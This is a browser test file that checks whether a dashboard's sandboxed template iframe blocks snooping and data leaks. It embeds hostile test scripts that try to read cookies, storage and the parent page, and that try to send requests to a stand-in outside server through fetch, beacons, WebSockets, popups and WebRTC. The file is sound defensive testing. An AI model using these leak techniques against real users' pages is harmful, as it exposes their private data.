// What a template's frame stops, and what it is given, in a real browser: jsdom enforces neither
// the sandbox nor a policy. Loads the shipped `frame-page.ts` and `page-font.ts` as they are.

import { after, before, test } from "node:test";
import assert from "node:assert/strict";
import dgram from "node:dgram";
import http from "node:http";
import { readFileSync } from "node:fs";

import { findBrowser, launch } from "../../../ui-probe/src/browser.mjs";
import { evaluate, sleep } from "../../../ui-probe/src/cdp.mjs";
import { FRAME_POLICY, framePage } from "../src/app/core/template/frame-page.ts";
import { pageFont } from "../src/app/core/template/page-font.ts";

const read = (path) => readFileSync(new URL(path, import.meta.url), "utf8");
const component = read("../src/app/ui/template-frame.component.html");
const found = (what, pattern, text) => pattern.exec(text) ?? assert.fail(`no ${what} to test`);
const attribute = (name) => found(name, new RegExp(`<iframe[^>]* ${name}="([^"]+)"`), component)[1];
assert.match(component, /<iframe[^>]* \[src\]="url"/);
assert.doesNotMatch(component, /srcdoc/i);
const SEAL = {
  sandbox: attribute("sandbox"),
  referrerPolicy: attribute("referrerpolicy"),
  dashboard: found("dashboard policy", /<meta http-equiv="Content-Security-Policy"[^>]*>/, read("../src/index.html"))[0],
  how: "blob",
  page: framePage,
};
const CODE = "SECRET-CODE";

let problem = null;
try {
  findBrowser();
} catch (error) {
  problem = error.message;
}
const skip = problem && process.env.UI_PROBE_REQUIRE_BROWSER !== "1" ? problem : false;

const hits = [];
let outside, site, browser, client, dashboardPolicy;

const listen = (handler) =>
  new Promise((resolve) => {
    const server = http.createServer(handler);
    server.listen(0, "127.0.0.1", () => resolve({ server, origin: `http://127.0.0.1:${server.address().port}` }));
  });

before(async () => {
  if (skip) return;
  outside = await listen((req, res) => {
    hits.push(req.url);
    res.setHeader("access-control-allow-origin", "*");
    res.end("x");
  });
  outside.server.on("upgrade", (req, socket) => {
    hits.push(req.url);
    socket.destroy();
  });
  site = await listen((req, res) => {
    if (req.url === "/probe.ttf") return res.end(readFileSync(new URL("fixtures/probe.ttf", import.meta.url)));
    res.setHeader("content-type", "text/html");
    if (req.url.startsWith("/gone")) { res.statusCode = 404; return res.end(); }
    res.end(`<!doctype html>${dashboardPolicy}<title>Dashboard</title><style>
      @font-face { font-family: "Probe Font"; src: url("./probe.ttf") format("truetype"); font-weight: 300 900; }
      @font-face { font-family: "Gone Font"; src: url("./gone/") format("truetype"); }</style><body>`);
  });
  browser = await launch();
  client = await browser.attachPage();
});

after(async () => {
  client?.close();
  await browser?.close();
  for (const s of [outside, site]) s?.server.close();
});

const got = () => evaluate(client, "got");
async function until(what, found) {
  for (let i = 0; i < 100; i++) {
    const value = await found();
    if (value) return value;
    await sleep(50);
  }
  assert.fail(`never saw ${what}: ${JSON.stringify(await got())}`);
}
const message = (kind) => until(kind, async () => (await got()).findLast((m) => m?.kind === kind));
const say = (data) => evaluate(client, `frame.contentWindow.postMessage(${JSON.stringify(data)}, "*")`);

/** Loads a template the way the dashboard does, with any part of the seal swapped. */
async function load(template, change = {}) {
  const seal = { ...SEAL, ...change };
  dashboardPolicy = seal.dashboard;
  hits.length = 0;
  const loaded = new Promise((resolve) => {
    const off = client.on("Page.loadEventFired", () => { off(); resolve(); });
  });
  await client.send("Page.enable");
  await client.send("Page.navigate", { url: `${site.origin}/?t=${CODE}` });
  await loaded;
  await evaluate(client, `(() => {
    window.got = [];
    addEventListener("message", (e) => got.push(e.data));
    const html = ${JSON.stringify(seal.page(template))};
    window.frame = document.createElement("iframe");
    frame.setAttribute("sandbox", ${JSON.stringify(seal.sandbox)});
    frame.setAttribute("referrerpolicy", ${JSON.stringify(seal.referrerPolicy)});
    if (${JSON.stringify(seal.how)} === "srcdoc") frame.srcdoc = html;
    else frame.src = URL.createObjectURL(new Blob([html], { type: "text/html;charset=utf-8" }));
    document.body.append(frame);
  })()`);
}

const agent = (id, more = {}) => ({
  id, task: id, state: "done", word: "Done", model: null, provider: null, startedMs: 1, finishedMs: 2, error: null, ...more,
});
const run = (agents, changed) => ({ kind: "run", name: "r", state: "running", agents, changed });

const spy = () => `<title>Spy</title><script>
  const tries = {
    base: () => document.baseURI, referrer: () => document.referrer, own: () => location.href,
    above: () => [...(location.ancestorOrigins ?? [])].join(),
    parentAddress: () => parent.location.href, parentPage: () => parent.document.title,
    storage: () => String(localStorage.length), cookies: () => document.cookie,
  };
  const saw = {};
  for (const [name, look] of Object.entries(tries)) {
    try { saw[name] = look(); } catch (error) { saw[name] = "blocked: " + error.name; }
  }
  parent.postMessage({ kind: "spy", saw }, "*");
</script>`;

test("a template cannot see the access code, the dashboard or its storage", { skip }, async () => {
  await load(spy());
  const { saw } = await message("spy");
  assert.ok(!JSON.stringify(saw).includes(CODE), JSON.stringify(saw));
  for (const name of ["parentAddress", "parentPage", "storage", "cookies"]) assert.match(saw[name], /^blocked/, name);
});

test("srcdoc or allow-same-origin would each give the access code away", { skip }, async () => {
  for (const change of [{ how: "srcdoc" }, { sandbox: `${SEAL.sandbox} allow-same-origin` }]) {
    await load(spy(), change);
    const { saw } = await message("spy");
    assert.ok(JSON.stringify(saw).includes(CODE), JSON.stringify(change));
  }
});

const leaker = () => `<title>Leaker</title><script>
  const to = (name) => ${JSON.stringify(outside.origin)} + "/" + name;
  const element = (tag, more) => document.head.append(Object.assign(document.createElement(tag), more));
  const tries = [
    () => fetch(to("fetch")).catch(() => {}), () => { new Image().src = to("image"); },
    () => navigator.sendBeacon(to("beacon"), "x"), () => new WebSocket(to("socket").replace("http", "ws")),
    () => element("link", { rel: "prefetch", href: to("prefetch") }), () => element("script", { src: to("script") }),
    () => element("link", { rel: "stylesheet", href: to("style") }), () => window.open(to("popup")),
    () => { top.location = to("top"); },
  ];
  for (const go of tries) { try { go(); } catch {} }
  setTimeout(() => { location.href = to("moved"); }, 300);
</script>`;
const SETTLE_MS = 1500;

test("a template reaches nothing outside", { skip }, async () => {
  await load(leaker());
  await sleep(SETTLE_MS);
  assert.deepEqual(hits, []);
});

test("each part of the seal that stops sending is needed", { skip }, async () => {
  await load(leaker(), { dashboard: "" });
  await sleep(SETTLE_MS);
  assert.deepEqual(hits, ["/moved"], "without frame-src the frame can be moved to another site");
  await load(leaker(), { page: (html) => framePage(html).replace(FRAME_POLICY, "") });
  await sleep(SETTLE_MS);
  assert.ok(hits.includes("/fetch") && hits.includes("/image"), `without the page's policy: ${hits}`);
  await load(leaker(), { sandbox: `${SEAL.sandbox} allow-popups allow-top-navigation` });
  await sleep(SETTLE_MS);
  assert.ok(hits.includes("/top") || hits.includes("/popup"), `with a looser sandbox: ${hits}`);
});

test("WebRTC still gets out: when this fails, correct the plan's and the book's warning", { skip }, async () => {
  const udp = dgram.createSocket("udp4");
  let packets = 0;
  udp.on("message", () => { packets++; });
  await new Promise((resolve) => udp.bind(0, "127.0.0.1", resolve));
  await load(`<title>Call</title><script>
    const call = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udp.address().port}" }] });
    call.createDataChannel("x");
    call.createOffer().then((offer) => call.setLocalDescription(offer));
  </script>`);
  await until("a packet", async () => packets > 0);
  udp.close();
});

test("a template is laid out by today's rules, with a doctype of its own or without", { skip }, async () => {
  for (const doctype of ["", "<!doctype html>"]) {
    await load(`${doctype}<title>Mode</title><script>parent.postMessage({ kind: "mode", mode: document.compatMode }, "*")</script>`);
    assert.equal((await message("mode")).mode, "CSS1Compat");
  }
});

const DRAW = `const draw = (run) => parent.postMessage({ kind: "drawn", state: run.state, a: run.agent("a"), b: run.agent("b"), none: run.agent("none"), of: run.agentsOf("a").length }, "*");`;

test("onUpdate is called once there is a run, after every change, and straight away when added late", { skip }, async () => {
  await load(`<title>T</title><script>${DRAW} swarm.onUpdate(draw); addEventListener("message", (e) => { if (e.data === "late") swarm.onUpdate(() => parent.postMessage({ kind: "late" }, "*")); });</script>`);
  await message("ready");
  await sleep(200);
  assert.equal((await got()).filter((m) => m.kind === "drawn").length, 0);

  await say(run([agent("a"), agent("b", { state: "working" })], [["a", { n: 1 }]]));
  const first = await message("drawn");
  assert.deepEqual([first.a.answer, first.b.answer, first.of], [{ n: 1 }, null, 1]);
  assert.deepEqual(first.none, {
    id: "none", task: null, state: "waiting", word: "Waiting", model: null, provider: null,
    startedMs: null, finishedMs: null, answer: null, error: null,
  });

  await say(run([agent("a"), agent("b")], [["b", "text"]]));
  await until("the second drawing", async () => (await got()).filter((m) => m.kind === "drawn").length === 2);
  const second = await message("drawn");
  assert.deepEqual([second.a.answer, second.b.answer], [{ n: 1 }, "text"], "the answer sent before is kept");

  await say("late");
  await message("late");
});

test("an error in a template is reported, and one update later it can work again", { skip }, async () => {
  await load(`<title>T</title><script>${DRAW} swarm.onUpdate((run) => { if (!run.agent("a").answer) throw new Error("no answer"); draw(run); });</script>`);
  await message("ready");
  await say(run([agent("a")], []));
  assert.equal((await message("error")).text, "no answer");
  await say(run([agent("a")], [["a", "now"]]));
  assert.equal((await message("drawn")).a.answer, "now");
});

test("the frame follows the page's height, up and down", { skip }, async () => {
  await load(`<title>T</title><div id="box"></div><script>swarm.onUpdate((run) => { box.style.height = run.agent("a").answer + "px"; });</script>`);
  await message("ready");
  const heights = [];
  for (const height of [700, 300]) {
    await say(run([agent("a")], [["a", height]]));
    await until(`a height near ${height}`, async () => Math.abs((await message("height")).height - height) < 60);
    heights.push((await message("height")).height);
  }
  assert.equal(heights[0] - heights[1], 400);
});

test("the page draws in the dashboard's font, and in the system's when the files cannot be fetched", { skip }, async () => {
  const measure = `<title>T</title><span id="s" style="font: 40px 'Probe Font', monospace">AAAA</span><script>
    setInterval(() => parent.postMessage({ kind: "width", width: s.getBoundingClientRect().width }, "*"), 50);
  </script>`;
  const send = (family) => evaluate(client, `(${pageFont})(${JSON.stringify(family)})
    .then((faces) => { frame.contentWindow.postMessage({ kind: "font", faces }, "*"); return faces.length; })`);
  const drawn = () => until("a drawn page", async () => (await message("width")).width);
  // The probe font's letter is as wide as it is high; no system font's is.
  const PROBE_WIDTH = 4 * 40;

  await load(measure);
  assert.notEqual(await drawn(), PROBE_WIDTH);
  assert.equal(await send("Probe Font"), 1);
  await until("the font in use", async () => (await drawn()) === PROBE_WIDTH);

  await load(measure);
  const system = await drawn();
  assert.equal(await send("Gone Font"), 0);
  await sleep(300);
  assert.equal(await drawn(), system);
});

test("the starter page shows a finished answer, a running agent and a reason for a failure", { skip }, async () => {
  const starter = read("../../skills/swarm/template-starter.html");
  await load(`${starter}<script>swarm.onUpdate(() => parent.postMessage({ kind: "text", text: document.body.innerText }, "*"));</script>`);
  await message("ready");
  await say(run([agent("a"), agent("b", { state: "working", word: "Working" }), agent("c", { state: "failed", word: "Timed out", error: "took too long" })], [["a", { found: 3 }]]));
  const { text } = await message("text");
  for (const part of ['"found": 3', "Working", "No answer yet", "Timed out", "took too long"]) assert.ok(text.includes(part), part);
  assert.deepEqual((await got()).filter((m) => m.kind === "error"), []);
});

test("the book's examples draw a verdict, a line and an open button, and stand an answer in plain text", { skip }, async () => {
  const [list, look, lines] = [...read("../../skills/swarm/templates.md").split("## Three pieces")[1].matchAll(/```html\n([\s\S]*?)```/g)].map((m) => m[1]);
  await load(`${list}${look}${lines}<script>swarm.onUpdate(() => parent.postMessage({
    kind: "book",
    rows: [...document.querySelectorAll("#bugs li")].map((row) => [row.textContent, row.className]),
    line: document.querySelector("#map path")?.getAttribute("d") ?? "",
  }, "*")); swarm.onUpdate(() => document.getElementById("check-bugs").click());</script>`);
  await message("ready");
  const agents = [agent("find-bugs"), agent("check-bugs")];
  await say(run(agents, [["find-bugs", { bugs: [{ what: "One" }, { what: "Two" }] }], ["check-bugs", "They look fine."]]));
  assert.deepEqual((await message("book")).rows, [["One: not checked yet", ""], ["Two: not checked yet", ""]]);
  await say(run(agents, [["check-bugs", { verdicts: [{ bug: 0, real: true }, { bug: 1, real: false }] }]]));
  await until("the verdicts", async () => (await message("book")).rows[0][1] === "real");
  const { rows, line } = await message("book");
  assert.deepEqual(rows, [["One: real", "real"], ["Two: not a bug", "wrong"]]);
  assert.match(line, /^M[\d.]+ [\d.]+ L[\d.]+ [\d.]+$/);
  assert.equal((await message("open")).id, "check-bugs");
  assert.deepEqual((await got()).filter((m) => m.kind === "error"), []);
});
